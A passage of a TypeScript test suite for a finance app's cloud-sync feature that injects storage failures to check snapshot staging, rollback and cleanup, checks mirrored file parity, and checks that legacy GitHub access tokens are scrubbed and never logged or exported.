      promoteDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      promoteDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      promoteDom.sandbox.window.stockData = [...localStockBeforeFail];

      const opTrace: string[] = [];
      const origPromoSetItem = promoteDom.sandbox.localStorage.setItem;
      const origPromoRemoveItem = promoteDom.sandbox.localStorage.removeItem;
      promoteDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_staging_v1') opTrace.push('set:staging');
        if (k === 'forecaster_pre_pull_local_snapshot_prev_v1') opTrace.push('set:prev');
        if (k === 'forecaster_pre_pull_local_snapshot_v1') opTrace.push('set:active');
        return origPromoSetItem(k, v);
      };
      promoteDom.sandbox.localStorage.removeItem = (k: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_staging_v1') opTrace.push('remove:staging');
        if (k === 'forecaster_pre_pull_local_snapshot_prev_v1') opTrace.push('remove:prev');
        if (k === 'forecaster_pre_pull_local_snapshot_v1') opTrace.push('remove:active');
        return origPromoRemoveItem(k);
      };
      vm.runInNewContext(cloudSyncCode, promoteDom.sandbox);

      promoteDom.toasts.length = 0;
      const promotePullOk = await promoteDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      const promotedRaw = promoteDom.storage.get('forecaster_pre_pull_local_snapshot_v1');
      const promotedSnap = promoteDom.sandbox.window.ForecasterCloudSync.getPrePullLocalSnapshot();
      const pulledTxnsAfterPromote = JSON.parse(promoteDom.storage.get('pro_transactions') || '[]');
      const rollbackOkAfterPromote = promoteDom.sandbox.window.ForecasterCloudSync.restorePrePullLocalSnapshot(true, { skipConfirm: true });

      const setStagingIdx = opTrace.indexOf('set:staging');
      const setPrevIdx = opTrace.indexOf('set:prev');
      const setActiveIdx = opTrace.indexOf('set:active');
      const removeStagingIdx = opTrace.indexOf('remove:staging');
      const removePrevIdx = opTrace.indexOf('remove:prev');

      assert(
        promotePullOk === true &&
        setStagingIdx === 0 &&
        setPrevIdx > setStagingIdx &&
        setActiveIdx > setPrevIdx &&
        removeStagingIdx > setActiveIdx &&
        removePrevIdx > setActiveIdx &&
        !opTrace.includes('remove:active') &&
        !promoteDom.storage.has('forecaster_pre_pull_local_snapshot_staging_v1') &&
        !promoteDom.storage.has('forecaster_pre_pull_local_snapshot_prev_v1') &&
        !!promotedRaw &&
        promotedRaw !== priorValidSnapshotSentinel &&
        promotedSnap?.data?.budgetLimits?.categories?.rent === 950 &&
        promotedSnap?.data?.stockData?.[0]?.id === 'stk_local_1' &&
        promotedSnap?.data?.vehicles?.[0]?.id === 'veh_local_1' &&
        promotedSnap?.data?.rentalProperties?.[0]?.id === 'rent_local_1' &&
        promotedSnap?.data?.userSettings?.theme === 'dark' &&
        pulledTxnsAfterPromote.some((t: any) => t.id === 'tx_owner_clean_1') &&
        rollbackOkAfterPromote === true &&
        assertFullLocalWorkspaceUnchanged(promoteDom),
        'PullSnapshot 16.3h (Scenario A): Successful staging -> prev backup -> promotion -> final verify -> cleanup of temp keys -> clean pull & rollback',
        `trace=${opTrace.join('->')} promotePullOk=${promotePullOk} rollbackOk=${rollbackOkAfterPromote}`
      );

      // 16.3i Scenario B — Promotion write failure: staging succeeds, active write fails -> pull aborts, active & staged preserved
      const promoFailDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
      });
      promoFailDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      promoFailDom.setConfirm(true);
      promoFailDom.sandbox.window.transactions = [...localUnsavedTxns];
      promoFailDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      promoFailDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      promoFailDom.sandbox.window.stockData = [...localStockBeforeFail];
      let remoteRenderedOnPromoFail = false;
      promoFailDom.sandbox.window.renderAllViews = () => { remoteRenderedOnPromoFail = true; };

      const origBSetItem = promoFailDom.sandbox.localStorage.setItem;
      promoFailDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_v1') {
          throw new Error('Simulated promotion write error');
        }
        return origBSetItem(k, v);
      };
      vm.runInNewContext(cloudSyncCode, promoFailDom.sandbox);

      promoFailDom.toasts.length = 0;
      const promoFailPullOk = await promoFailDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      const promoFailErr = String(promoFailDom.sandbox.window.ForecasterCloudSync._lastPullError || '');
      const promoFailStagedRaw = promoFailDom.storage.get('forecaster_pre_pull_local_snapshot_staging_v1');

      assert(
        promoFailPullOk === false &&
        promoFailDom.storage.get('forecaster_pre_pull_local_snapshot_v1') === priorValidSnapshotSentinel &&
        !!promoFailStagedRaw &&
        JSON.parse(promoFailStagedRaw)?.data?.budgetLimits?.expense === 1850 &&
        assertFullLocalWorkspaceUnchanged(promoFailDom) &&
        !remoteRenderedOnPromoFail &&
        !promoFailDom.toasts.some(t => t.variant === 'success') &&
        promoFailDom.toasts.some(t => t.variant === 'error') &&
        promoFailErr.toLowerCase().includes('restored'),
        'PullSnapshot 16.3i (Scenario B): Promotion write failure aborts pull, keeps previous active snapshot + staged snapshot intact, and preserves workspace',
        `pullOk=${promoFailPullOk} err=${promoFailErr}`
      );

      // 16.3j Scenario C — Final verification failure: promotion write succeeds but active read-back is corrupt -> aborts & restores previous snapshot
      const finalFailDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
      });
      finalFailDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      finalFailDom.setConfirm(true);
      finalFailDom.sandbox.window.transactions = [...localUnsavedTxns];
      finalFailDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      finalFailDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      finalFailDom.sandbox.window.stockData = [...localStockBeforeFail];
      let remoteRenderedOnFinalFail = false;
      finalFailDom.sandbox.window.renderAllViews = () => { remoteRenderedOnFinalFail = true; };

      const origCSetItem = finalFailDom.sandbox.localStorage.setItem;
      const origCGetItem = finalFailDom.sandbox.localStorage.getItem;
      let activeWriteCount = 0;
      let corruptFirstPromotedRead = false;
      finalFailDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_v1') {
          activeWriteCount++;
          if (activeWriteCount === 1) {
            corruptFirstPromotedRead = true;
            return origCSetItem(k, '{corrupted_active_snapshot_payload');
          }
        }
        return origCSetItem(k, v);
      };
      finalFailDom.sandbox.localStorage.getItem = (k: string) => {
        const val = origCGetItem(k);
        if (k === 'forecaster_pre_pull_local_snapshot_v1' && corruptFirstPromotedRead) {
          corruptFirstPromotedRead = false;
          return '{corrupted_active_snapshot_payload';
        }
        return val;
      };
      vm.runInNewContext(cloudSyncCode, finalFailDom.sandbox);

      finalFailDom.toasts.length = 0;
      const finalFailPullOk = await finalFailDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      const finalFailErr = String(finalFailDom.sandbox.window.ForecasterCloudSync._lastPullError || '');

      assert(
        finalFailPullOk === false &&
        activeWriteCount === 2 &&
        finalFailDom.storage.get('forecaster_pre_pull_local_snapshot_v1') === priorValidSnapshotSentinel &&
        finalFailDom.storage.has('forecaster_pre_pull_local_snapshot_staging_v1') &&
        assertFullLocalWorkspaceUnchanged(finalFailDom) &&
        !remoteRenderedOnFinalFail &&
        !finalFailDom.toasts.some(t => t.variant === 'success') &&
        finalFailDom.toasts.some(t => t.variant === 'error') &&
        finalFailErr.toLowerCase().includes('restored'),
        'PullSnapshot 16.3j (Scenario C): Final active verification failure aborts pull cleanly, restores previous active snapshot, and applies no remote data',
        `pullOk=${finalFailPullOk} activeWrites=${activeWriteCount} err=${finalFailErr}`
      );

      // 16.3k Scenario D — Recovery failure: both promotion AND active restoration fail -> retains backup + staging, reports critical manual recovery error
      const doubleFailDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
      });
      doubleFailDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      doubleFailDom.setConfirm(true);
      doubleFailDom.sandbox.window.transactions = [...localUnsavedTxns];
      doubleFailDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      doubleFailDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      doubleFailDom.sandbox.window.stockData = [...localStockBeforeFail];
      let remoteRenderedOnDoubleFail = false;
      doubleFailDom.sandbox.window.renderAllViews = () => { remoteRenderedOnDoubleFail = true; };

      const origDSetItem = doubleFailDom.sandbox.localStorage.setItem;
      let dActiveSetCalls = 0;
      doubleFailDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_v1') {
          dActiveSetCalls++;
          if (dActiveSetCalls === 1) {
            // Promotion corrupts active slot before throwing/failing verification
            origDSetItem(k, '{corrupt_after_failed_promotion');
            throw new Error('PromotionWriteError: device write fault');
          }
          throw new Error('RestorationWriteError: active key locked after fault');
        }
        return origDSetItem(k, v);
      };
      vm.runInNewContext(cloudSyncCode, doubleFailDom.sandbox);

      doubleFailDom.toasts.length = 0;
      const doubleFailPullOk = await doubleFailDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      const doubleFailErr = String(doubleFailDom.sandbox.window.ForecasterCloudSync._lastPullError || '');
      const preservedPrevCopy = doubleFailDom.storage.get('forecaster_pre_pull_local_snapshot_prev_v1');
      const preservedStagedCopy = doubleFailDom.storage.get('forecaster_pre_pull_local_snapshot_staging_v1');

      assert(
        doubleFailPullOk === false &&
        dActiveSetCalls === 2 &&
        preservedPrevCopy === priorValidSnapshotSentinel &&
        !!preservedStagedCopy &&
        JSON.parse(preservedStagedCopy)?.data?.transactions?.[0]?.id === 'tx_local_unsaved_1' &&
        doubleFailErr.includes('CRITICAL RECOVERY ERROR') &&
        doubleFailErr.toLowerCase().includes('manual recovery') &&
        !/snapshot was restored/i.test(doubleFailErr) &&
        assertFullLocalWorkspaceUnchanged(doubleFailDom) &&
        !remoteRenderedOnDoubleFail &&
        !doubleFailDom.toasts.some(t => t.variant === 'success') &&
        doubleFailDom.toasts.some(t => t.variant === 'error'),
        'PullSnapshot 16.3k (Scenario D): Double failure (promotion + restore) retains prev backup & staged copies, reports manual recovery error without claiming restoration',
        `pullOk=${doubleFailPullOk} calls=${dActiveSetCalls} err=${doubleFailErr}`
      );

      // 16.3l Scenario E — Storage quota failure across recovery stages (prev backup write & active promotion write)
      for (const quotaStageKey of ['forecaster_pre_pull_local_snapshot_prev_v1', 'forecaster_pre_pull_local_snapshot_v1'] as const) {
        const stageQuotaDom = createMockDomEnv({
          ...seedFullLocalWorkspace(),
          forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
        });
        stageQuotaDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
        stageQuotaDom.setConfirm(true);
        stageQuotaDom.sandbox.window.transactions = [...localUnsavedTxns];
        stageQuotaDom.sandbox.window.accounts = [...localAccountsBeforeFail];
        stageQuotaDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
        stageQuotaDom.sandbox.window.stockData = [...localStockBeforeFail];
        let remoteRenderedStageQuota = false;
        stageQuotaDom.sandbox.window.renderAllViews = () => { remoteRenderedStageQuota = true; };

        const origEQSetItem = stageQuotaDom.sandbox.localStorage.setItem;
        stageQuotaDom.sandbox.localStorage.setItem = (k: string, v: string) => {
          if (k === quotaStageKey) {
            throw new Error(`QuotaExceededError: Storage quota exceeded writing ${quotaStageKey}`);
          }
          return origEQSetItem(k, v);
        };
        vm.runInNewContext(cloudSyncCode, stageQuotaDom.sandbox);

        stageQuotaDom.toasts.length = 0;
        const eqPullOk = await stageQuotaDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
        const eqStagedRaw = stageQuotaDom.storage.get('forecaster_pre_pull_local_snapshot_staging_v1');

        assert(
          eqPullOk === false &&
          stageQuotaDom.storage.get('forecaster_pre_pull_local_snapshot_v1') === priorValidSnapshotSentinel &&
          !!eqStagedRaw &&
          JSON.parse(eqStagedRaw)?.data?.transactions?.[0]?.id === 'tx_local_unsaved_1' &&
          assertFullLocalWorkspaceUnchanged(stageQuotaDom) &&
          !remoteRenderedStageQuota &&
          !stageQuotaDom.toasts.some(t => t.variant === 'success') &&
          stageQuotaDom.toasts.some(t => t.variant === 'error'),
          `PullSnapshot 16.3l (Scenario E: quota on ${quotaStageKey}): Aborts pull without losing active snapshot, staged snapshot, or local workspace`,
          `pullOk=${eqPullOk}`
        );
      }

      const priorStagingSentinel = JSON.stringify({
        snapshotVersion: '1.0.0',
        reason: 'prior_valid_staging_copy',
        targetVaultId: ownerAVault,
        capturedAt: '2026-11-14T08:00:00.000Z',
        data: {
          transactions: localUnsavedTxns,
          accounts: localAccountsBeforeFail,
          budgetLimits: localBudgetsBeforeFail,
          stockData: localStockBeforeFail
        },
        rawKeys: {
          pro_transactions: JSON.stringify(localUnsavedTxns),
          pro_accounts: JSON.stringify(localAccountsBeforeFail),
          pro_budget_limits: JSON.stringify(localBudgetsBeforeFail),
          pro_stock: JSON.stringify(localStockBeforeFail),
          pro_vehicles: JSON.stringify(localVehiclesBeforeFail),
          pro_rental_properties_v1: JSON.stringify(localRentalsBeforeFail),
          pro_theme: localThemeBeforeFail
        }
      });
      const priorPrevSentinel = JSON.stringify({
        snapshotVersion: '1.0.0',
        reason: 'prior_valid_prev_copy',
        targetVaultId: ownerAVault,
        capturedAt: '2026-11-13T09:30:00.000Z',
        data: {
          transactions: localUnsavedTxns,
          accounts: localAccountsBeforeFail,
          budgetLimits: localBudgetsBeforeFail,
          stockData: localStockBeforeFail
        },
        rawKeys: {
          pro_transactions: JSON.stringify(localUnsavedTxns),
          pro_accounts: JSON.stringify(localAccountsBeforeFail),
          pro_budget_limits: JSON.stringify(localBudgetsBeforeFail),
          pro_stock: JSON.stringify(localStockBeforeFail),
          pro_vehicles: JSON.stringify(localVehiclesBeforeFail),
          pro_rental_properties_v1: JSON.stringify(localRentalsBeforeFail),
          pro_theme: localThemeBeforeFail
        }
      });

      // 16.3m Existing valid staging snapshot preservation on staging write failure
      const keepStageDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel,
        forecaster_pre_pull_local_snapshot_prev_v1: priorPrevSentinel,
        forecaster_pre_pull_local_snapshot_staging_v1: priorStagingSentinel
      });
      keepStageDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      keepStageDom.setConfirm(true);
      keepStageDom.sandbox.window.transactions = [...localUnsavedTxns];
      keepStageDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      keepStageDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      keepStageDom.sandbox.window.stockData = [...localStockBeforeFail];
      let keepStageRemoteRender = false;
      keepStageDom.sandbox.window.renderAllViews = () => { keepStageRemoteRender = true; };

      const origKeepStageSet = keepStageDom.sandbox.localStorage.setItem;
      keepStageDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_staging_v1') {
          throw new Error('QuotaExceededError: staging write blocked');
        }
        return origKeepStageSet(k, v);
      };
      vm.runInNewContext(cloudSyncCode, keepStageDom.sandbox);

      keepStageDom.toasts.length = 0;
      const keepStagePullOk = await keepStageDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      assert(
        keepStagePullOk === false &&
        keepStageDom.storage.get('forecaster_pre_pull_local_snapshot_staging_v1') === priorStagingSentinel &&
        keepStageDom.storage.get('forecaster_pre_pull_local_snapshot_v1') === priorValidSnapshotSentinel &&
        keepStageDom.storage.get('forecaster_pre_pull_local_snapshot_prev_v1') === priorPrevSentinel &&
        assertFullLocalWorkspaceUnchanged(keepStageDom) &&
        !keepStageRemoteRender &&
        !keepStageDom.toasts.some(t => t.variant === 'success') &&
        keepStageDom.toasts.some(t => t.variant === 'error'),
        'PullSnapshot 16.3m: Existing valid staging snapshot remains byte-for-byte unchanged when writing a new staging snapshot fails',
        `pullOk=${keepStagePullOk}`
      );

      // 16.3n Existing valid previous snapshot preservation on previous-snapshot write failure
      const keepPrevDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel,
        forecaster_pre_pull_local_snapshot_prev_v1: priorPrevSentinel
      });
      keepPrevDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      keepPrevDom.setConfirm(true);
      keepPrevDom.sandbox.window.transactions = [...localUnsavedTxns];
      keepPrevDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      keepPrevDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      keepPrevDom.sandbox.window.stockData = [...localStockBeforeFail];
      let keepPrevRemoteRender = false;
      keepPrevDom.sandbox.window.renderAllViews = () => { keepPrevRemoteRender = true; };

      const origKeepPrevSet = keepPrevDom.sandbox.localStorage.setItem;
      keepPrevDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_prev_v1') {
          throw new Error('WriteError: failed saving new previous snapshot copy');
        }
        return origKeepPrevSet(k, v);
      };
      vm.runInNewContext(cloudSyncCode, keepPrevDom.sandbox);

      keepPrevDom.toasts.length = 0;
      const keepPrevPullOk = await keepPrevDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      const newStagedOnKeepPrev = keepPrevDom.storage.get('forecaster_pre_pull_local_snapshot_staging_v1');
      assert(
        keepPrevPullOk === false &&
        keepPrevDom.storage.get('forecaster_pre_pull_local_snapshot_prev_v1') === priorPrevSentinel &&
        keepPrevDom.storage.get('forecaster_pre_pull_local_snapshot_v1') === priorValidSnapshotSentinel &&
        !!newStagedOnKeepPrev &&
        JSON.parse(newStagedOnKeepPrev)?.data?.transactions?.[0]?.id === 'tx_local_unsaved_1' &&
        assertFullLocalWorkspaceUnchanged(keepPrevDom) &&
        !keepPrevRemoteRender &&
        !keepPrevDom.toasts.some(t => t.variant === 'success') &&
        keepPrevDom.toasts.some(t => t.variant === 'error'),
        'PullSnapshot 16.3n: Existing valid previous snapshot remains byte-for-byte unchanged, active unchanged, and staged copy retained on prev-backup write failure',
        `pullOk=${keepPrevPullOk}`
      );

      // 16.3o Existing recovery copies preserved during quota failure across all 3 pre-populated keys
      for (const allThreeQuotaKey of [
        'forecaster_pre_pull_local_snapshot_staging_v1',
        'forecaster_pre_pull_local_snapshot_prev_v1',
        'forecaster_pre_pull_local_snapshot_v1'
      ] as const) {
        const allThreeDom = createMockDomEnv({
          ...seedFullLocalWorkspace(),
          forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel,
          forecaster_pre_pull_local_snapshot_prev_v1: priorPrevSentinel,
          forecaster_pre_pull_local_snapshot_staging_v1: priorStagingSentinel
        });
        allThreeDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
        allThreeDom.setConfirm(true);
        allThreeDom.sandbox.window.transactions = [...localUnsavedTxns];
        allThreeDom.sandbox.window.accounts = [...localAccountsBeforeFail];
        allThreeDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
        allThreeDom.sandbox.window.stockData = [...localStockBeforeFail];
        let allThreeRemoteRender = false;
        allThreeDom.sandbox.window.renderAllViews = () => { allThreeRemoteRender = true; };

        const origAllThreeSet = allThreeDom.sandbox.localStorage.setItem;
        allThreeDom.sandbox.localStorage.setItem = (k: string, v: string) => {
          if (k === allThreeQuotaKey) {
            throw new Error(`QuotaExceededError: quota exhausted on ${allThreeQuotaKey}`);
          }
          return origAllThreeSet(k, v);
        };
        vm.runInNewContext(cloudSyncCode, allThreeDom.sandbox);

        allThreeDom.toasts.length = 0;
        const allThreePullOk = await allThreeDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
        const curActive = allThreeDom.storage.get('forecaster_pre_pull_local_snapshot_v1');
        const curPrev = allThreeDom.storage.get('forecaster_pre_pull_local_snapshot_prev_v1');
        const curStaging = allThreeDom.storage.get('forecaster_pre_pull_local_snapshot_staging_v1');

        assert(
          allThreePullOk === false &&
          curActive === priorValidSnapshotSentinel &&
          !!curPrev &&
          JSON.parse(curPrev)?.data?.transactions?.[0]?.id === 'tx_local_unsaved_1' &&
          !!curStaging &&
          JSON.parse(curStaging)?.data?.transactions?.[0]?.id === 'tx_local_unsaved_1' &&
          assertFullLocalWorkspaceUnchanged(allThreeDom) &&
          !allThreeRemoteRender &&
          !allThreeDom.toasts.some(t => t.variant === 'success') &&
          allThreeDom.toasts.some(t => t.variant === 'error'),
          `PullSnapshot 16.3o (quota on ${allThreeQuotaKey}): All existing valid recovery copies remain intact and zero remote data applied`,
          `pullOk=${allThreePullOk}`
        );
      }

      // 16.3p Successful cleanup safety: removes temp keys only when promoted active snapshot is verified, never removing the only remaining valid recovery copy
      const guardedCleanDom = createMockDomEnv({
        ...seedFullLocalWorkspace(),
        forecaster_pre_pull_local_snapshot_v1: priorValidSnapshotSentinel
      });
      guardedCleanDom.setFetch(async (url: string, opts?: any) => fetch(`${p1123Srv.baseUrl}${url}`, opts as any));
      guardedCleanDom.setConfirm(true);
      guardedCleanDom.sandbox.window.transactions = [...localUnsavedTxns];
      guardedCleanDom.sandbox.window.accounts = [...localAccountsBeforeFail];
      guardedCleanDom.sandbox.window.budgetLimits = JSON.parse(JSON.stringify(localBudgetsBeforeFail));
      guardedCleanDom.sandbox.window.stockData = [...localStockBeforeFail];
      let guardedRemoteRender = false;
      guardedCleanDom.sandbox.window.renderAllViews = () => { guardedRemoteRender = true; };

      // Simulate active key disappearing immediately after Stage 5 check (before Stage 6 pre-cleanup re-verification)
      const origGuardedGet = guardedCleanDom.sandbox.localStorage.getItem;
      let activeReadsAfterPromotion = 0;
      let sawActivePromotionSet = false;
      const origGuardedSet = guardedCleanDom.sandbox.localStorage.setItem;
      guardedCleanDom.sandbox.localStorage.setItem = (k: string, v: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_v1' && activeReadsAfterPromotion === 0 && v !== priorValidSnapshotSentinel) {
          sawActivePromotionSet = true;
        }
        return origGuardedSet(k, v);
      };
      guardedCleanDom.sandbox.localStorage.getItem = (k: string) => {
        if (k === 'forecaster_pre_pull_local_snapshot_v1' && sawActivePromotionSet) {
          activeReadsAfterPromotion++;
          if (activeReadsAfterPromotion >= 2) {
            return null;
          }
        }
        return origGuardedGet(k);
      };
      vm.runInNewContext(cloudSyncCode, guardedCleanDom.sandbox);

      guardedCleanDom.toasts.length = 0;
      const guardedPullOk = await guardedCleanDom.sandbox.window.ForecasterCloudSync.restoreHistory(true, { skipConfirm: true });
      assert(
        guardedPullOk === false &&
        !guardedRemoteRender &&
        guardedCleanDom.storage.has('forecaster_pre_pull_local_snapshot_staging_v1') &&
        guardedCleanDom.storage.get('forecaster_pre_pull_local_snapshot_prev_v1') === priorValidSnapshotSentinel &&
        assertFullLocalWorkspaceUnchanged(guardedCleanDom) &&
        !guardedCleanDom.toasts.some(t => t.variant === 'success'),
        'PullSnapshot 16.3p: Conservative cleanup refuses to delete temp recovery copies and aborts pull if active snapshot becomes invalid before cleanup',
        `guardedPullOk=${guardedPullOk} activeReads=${activeReadsAfterPromotion}`
      );

      // 16.4 Mirrored src/ and public/ file synchronization parity
      const mirrorPairs: Array<[string, string]> = [
        ['index.html', 'public/index.html'],
        ['src/styles/forecaster.css', 'public/styles/forecaster.css'],
        ['src/scripts/auth-manager.js', 'public/scripts/auth-manager.js'],
        ['src/scripts/cloud-sync.js', 'public/scripts/cloud-sync.js'],
        ['src/scripts/github-sync.js', 'public/scripts/github-sync.js'],
        ['src/scripts/supabase-bridge.js', 'public/scripts/supabase-bridge.js'],
        ['src/scripts/app-core.js', 'public/scripts/app-core.js'],
        ['src/scripts/app-modules.js', 'public/scripts/app-modules.js'],
        ['src/scripts/workspace-controls.js', 'public/scripts/workspace-controls.js']
      ];
      const mirrorMismatches = mirrorPairs.filter(([a, b]) => {
        const aBuf = fs.readFileSync(path.resolve(process.cwd(), a));
        const bBuf = fs.readFileSync(path.resolve(process.cwd(), b));
        return !aBuf.equals(bBuf);
      });
      assert(
        mirrorMismatches.length === 0,
        'SyncParity 16.4: index.html and modified src/scripts/* files match public/ mirrors byte-for-byte',
        mirrorMismatches.map(([a, b]) => `${a} !== ${b}`).join(', ')
      );

      // =========================================================================
      // 17. Phase 1.1.2.4: GitHub Sync Credential Security & Web Crypto Snapshot Encryption
      // =========================================================================
      console.log('\n--- Test Category 17: GitHub Sync Volatile PAT & Web Crypto AES-256-GCM Snapshot Encryption ---');
      const ghSyncCode = fs.readFileSync(path.resolve(process.cwd(), 'src/scripts/github-sync.js'), 'utf-8');

      // 17.1 PAT persistence, legacy scrubbing, non-exposure & session reload lifecycle
      const legacyPatSecret = makeTestPatFixture('LEGACY_EXPOSED_9988');
      const sessionPatSecret = makeTestPatFixture('SESSION_ONLY_445566');
      const dupPatFixture = makeTestPatFixture('DUPLICATE_LEGACY');
      const legacyInitDom = createMockDomEnv({
        forecaster_github_sync_config: JSON.stringify({
          token: legacyPatSecret,
          pat: dupPatFixture,
          mode: 'repo',
          gistId: 'gist_nonsecret_77',
          repo: 'alice/ledger-vault',
          owner: 'alice',
          branch: 'production',
          filePath: 'finances/ledger.json',
          lastSync: '2026-11-10T00:00:00.000Z',
          autoSync: true
        })
      });
      let networkCalledOnInit = false;
      legacyInitDom.setFetch(async () => {
        networkCalledOnInit = true;
        throw new Error('Unexpected fetch during init');
      });
      vm.runInNewContext(ghSyncCode, legacyInitDom.sandbox);

      const scrubbedStoredRaw = legacyInitDom.storage.get('forecaster_github_sync_config') || '{}';
      const scrubbedStoredObj = JSON.parse(scrubbedStoredRaw);
      const initConfigResp = legacyInitDom.sandbox.window.ForecasterGitHubSync.getConfig();
      const exportedGhSettings = legacyInitDom.sandbox.window.ForecasterGitHubSync.exportSettings();
      const allInitLogs = JSON.stringify(legacyInitDom.consoleLogs);

      assert(
        !scrubbedStoredRaw.includes(legacyPatSecret) &&
        !scrubbedStoredRaw.includes(dupPatFixture) &&
        !Object.prototype.hasOwnProperty.call(scrubbedStoredObj, 'token') &&
        !Object.prototype.hasOwnProperty.call(scrubbedStoredObj, 'pat') &&
        scrubbedStoredObj.mode === 'repo' &&
        scrubbedStoredObj.gistId === 'gist_nonsecret_77' &&
        scrubbedStoredObj.repo === 'alice/ledger-vault' &&
        scrubbedStoredObj.owner === 'alice' &&
        scrubbedStoredObj.branch === 'production' &&
        scrubbedStoredObj.filePath === 'finances/ledger.json' &&
        scrubbedStoredObj.autoSync === true &&
        legacyInitDom.sandbox.window.ForecasterGitHubSync.hasSessionToken() === false &&
        !Object.prototype.hasOwnProperty.call(initConfigResp, 'token') &&
        !JSON.stringify(exportedGhSettings).includes(legacyPatSecret) &&
        !allInitLogs.includes(legacyPatSecret) &&
        !networkCalledOnInit,
        'GitHubPAT 17.1a: Initialization scrubs legacy PATs while preserving all non-secret settings without logging, exporting, loading into volatile memory, or transmitting them'
      );

      // Saving GitHub settings with a PAT keeps PAT only in volatile memory, clears input, never saves to localStorage, and never returns token
      const ghFormEl = legacyInitDom.getOrCreateEl('github-sync-form', 'form');
      const ghTokenEl = legacyInitDom.getOrCreateEl('gh-sync-token', 'input');
      const ghModeEl = legacyInitDom.getOrCreateEl('gh-sync-mode', 'select');
      const ghGistEl = legacyInitDom.getOrCreateEl('gh-sync-gist-id', 'input');
      const ghRepoEl = legacyInitDom.getOrCreateEl('gh-sync-repo', 'input');
      const ghBranchEl = legacyInitDom.getOrCreateEl('gh-sync-branch', 'input');
      const ghAutoEl = legacyInitDom.getOrCreateEl('gh-sync-autosync', 'input');
      const ghClearBtnEl = legacyInitDom.getOrCreateEl('gh-clear-credentials-btn', 'button');
      const ghBadgeEl = legacyInitDom.getOrCreateEl('gh-sync-status-badge', 'span');
      const ghTokenStatusEl = legacyInitDom.getOrCreateEl('gh-sync-token-status', 'span');
      const ghPassEl = legacyInitDom.getOrCreateEl('gh-sync-passphrase', 'input');
      const ghPassConfirmEl = legacyInitDom.getOrCreateEl('gh-sync-passphrase-confirm', 'input');
      const ghBannerEl = legacyInitDom.getOrCreateEl('gh-sync-snapshot-banner', 'div');
      const ghPushBtnEl = legacyInitDom.getOrCreateEl('gh-push-btn', 'button');
      const ghPullBtnEl = legacyInitDom.getOrCreateEl('gh-pull-btn', 'button');
      legacyInitDom.getOrCreateEl('gh-sync-gist-wrap', 'div');
      legacyInitDom.getOrCreateEl('gh-sync-repo-wrap', 'div');

      legacyInitDom.dispatchWindowEvent('DOMContentLoaded');
      ghModeEl.value = 'repo';
      ghRepoEl.value = 'bob/clean-vault';
      ghBranchEl.value = 'main';
      ghAutoEl.checked = true;
      ghTokenEl.value = sessionPatSecret;
      ghFormEl.dispatchEvent('submit');

      const afterFormSaveRaw = legacyInitDom.storage.get('forecaster_github_sync_config') || '{}';
      const afterFormSaveObj = JSON.parse(afterFormSaveRaw);
